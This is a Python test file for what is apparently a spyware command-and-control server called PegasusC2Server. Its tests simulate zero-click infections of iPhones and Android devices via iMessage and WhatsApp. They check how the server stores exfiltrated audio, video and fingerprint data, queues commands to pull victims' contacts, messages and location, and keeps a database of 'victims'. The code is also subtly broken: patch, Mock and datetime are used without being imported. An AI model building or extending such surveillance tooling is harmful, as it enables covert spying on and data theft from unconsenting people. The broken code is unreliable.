"""
Integration tests for server components
"""
import pytest
import asyncio
import json
import tempfile
import os
import sys
from pathlib import Path

# Add project root to path
project_root = Path(__file__).parent.parent.parent
sys.path.insert(0, str(project_root))

from server.main import PegasusC2Server
from server.db import DatabaseManager

class TestServerIntegration:
    """Integration tests for server components"""
    
    @pytest.fixture
    def temp_db_path(self, temp_dir):
        """Create temporary database path"""
        return os.path.join(temp_dir, "integration_test.db")
    
    @pytest.fixture
    def server_with_db(self, temp_db_path):
        """Create server with real database"""
        with patch('server.main.QuantumEncryption'), \
             patch('server.main.ExploitDatabase'), \
             patch('server.main.AIExploitMutator'):
            
            server = PegasusC2Server()
            server.db = DatabaseManager(temp_db_path)
            server.encryption = Mock()
            server.exploit_db = Mock()
            server.ai_mutator = Mock()
            return server
    
    @pytest.mark.asyncio
    async def test_full_infection_workflow(self, server_with_db):
        """Test complete infection workflow from connection to data storage"""
        # Simulate client connection
        client_id = "integration_test_client"
        server_with_db.active_connections[client_id] = {
            'socket': Mock(),
            'address': ("127.0.0.1", 12345),
            'connected_at': datetime.now(),
            'last_heartbeat': datetime.now(),
            'status': 'active',
            'platform': 'unknown',
            'capabilities': []
        }
        
        # Simulate infection report
        infection_data = {
            'type': 'infection_report',
            'platform': 'ios',
            'app_used': 'imessage',
            'infection_method': 'zero_click',
            'capabilities': ['camera', 'microphone', 'location'],
            'location': {'lat': 40.7128, 'lng': -74.0060},
            'metadata': {'version': '1.0', 'device_model': 'iPhone 14'}
        }
        
        await server_with_db.process_client_data(client_id, infection_data)
        
        # Verify infection was stored in database
        victims = server_with_db.db.get_active_victims()
        assert len(victims) == 1
        assert victims[0]['device_id'] == client_id
        assert victims[0]['platform'] == 'ios'
        assert 'camera' in victims[0]['capabilities']
        
        # Simulate data exfiltration
        exfil_data = {
            'type': 'data_exfiltration',
            'data': {
                'streams': [
                    {'type': 'audio', 'data': b'test_audio_data'},
                    {'type': 'video', 'data': b'test_video_data'}
                ],
                'biometrics': [
                    {'type': 'fingerprint', 'data': b'fingerprint_data', 'confidence': 0.95}
                ]
            }
        }
        
        await server_with_db.process_client_data(client_id, exfil_data)
        
        # Verify exfiltrated data was stored
        streams = server_with_db.db.get_victim_streams(client_id)
        assert len(streams) == 2
        assert streams[0]['type'] == 'audio'
        assert streams[1]['type'] == 'video'
        
        # Verify statistics were updated
        stats = server_with_db.get_statistics()
        assert stats['total_infections'] == 1
        assert stats['data_exfiltrated'] > 0
    
    @pytest.mark.asyncio
    async def test_command_queue_processing(self, server_with_db):
        """Test command queue processing with real database"""
        client_id = "command_test_client"
        server_with_db.active_connections[client_id] = {
            'socket': Mock(),
            'address': ("127.0.0.1", 12345),
            'connected_at': datetime.now(),
            'last_heartbeat': datetime.now(),
            'status': 'active',
            'platform': 'unknown',
            'capabilities': []
        }
        
        # Queue multiple commands
        commands = [
            {'type': 'get_contacts', 'id': 1},
            {'type': 'get_messages', 'id': 2},
            {'type': 'get_location', 'id': 3}
        ]
        
        for command in commands:
            server_with_db.queue_command(client_id, command)
        
        # Verify commands were queued
        assert len(server_with_db.command_queue[client_id]) == 3
        
        # Process command queue
        server_with_db.running = True
        await server_with_db.process_command_queue()
        
        # Verify commands were sent (socket.send should be called)
        assert server_with_db.active_connections[client_id]['socket'].send.call_count == 3
    
    def test_database_persistence_across_restarts(self, temp_db_path):
        """Test that data persists across server restarts"""
        # Create first server instance
        db1 = DatabaseManager(temp_db_path)
        
        # Store some data
        db1.store_infection_report("persistent_device", {
            'platform': 'android',
            'app_used': 'whatsapp',
            'infection_method': 'zero_click'
        })
        
        # Close first instance
        del db1
        
        # Create second server instance with same database
        db2 = DatabaseManager(temp_db_path)
        
        # Verify data persisted
        victims = db2.get_active_victims()
        assert len(victims) == 1
        assert victims[0]['device_id'] == "persistent_device"
        assert victims[0]['platform'] == 'android'
    
    @pytest.mark.asyncio
    async def test_concurrent_client_handling(self, server_with_db):
        """Test handling multiple concurrent clients"""
        client_ids = [f"client_{i}" for i in range(5)]
        
        # Add multiple clients
        for client_id in client_ids:
            server_with_db.active_connections[client_id] = {
                'socket': Mock(),
                'address': ("127.0.0.1", 12345 + int(client_id.split('_')[1])),
                'connected_at': datetime.now(),
                'last_heartbeat': datetime.now(),
                'status': 'active',
                'platform': 'unknown',
                'capabilities': []
            }
        
        # Simulate concurrent infection reports
        tasks = []
        for i, client_id in enumerate(client_ids):
            data = {
                'type': 'infection_report',
                'platform': 'ios' if i % 2 == 0 else 'android',
                'app_used': 'imessage' if i % 2 == 0 else 'whatsapp',
                'infection_method': 'zero_click'
            }
            task = server_with_db.process_client_data(client_id, data)
            tasks.append(task)
        
        # Wait for all tasks to complete
        await asyncio.gather(*tasks)
        
        # Verify all infections were processed
        assert server_with_db.stats['total_infections'] == 5
        
        # Verify all victims were stored in database
        victims = server_with_db.db.get_active_victims()
        assert len(victims) == 5
        
        # Verify statistics
        stats = server_with_db.get_statistics()
        assert stats['active_connections'] == 5
    
    def test_database_cleanup_and_backup(self, temp_db_path):
        """Test database cleanup and backup functionality"""
        db = DatabaseManager(temp_db_path)
        
        # Add some test data
        for i in range(10):
            db.store_infection_report(f"device_{i}", {
                'platform': 'ios',
                'app_used': 'imessage'
            })
        
        # Verify data exists
        victims = db.get_active_victims()
        assert len(victims) == 10
        
        # Test backup
        backup_path = temp_db_path + ".backup"
        result = db.backup_database(backup_path)
        assert result is True
        assert os.path.exists(backup_path)
        
        # Test cleanup (clean all data)
        result = db.cleanup_old_data(0)
        assert result is True
        
        # Verify data was cleaned
        victims = db.get_active_victims()
        assert len(victims) == 0
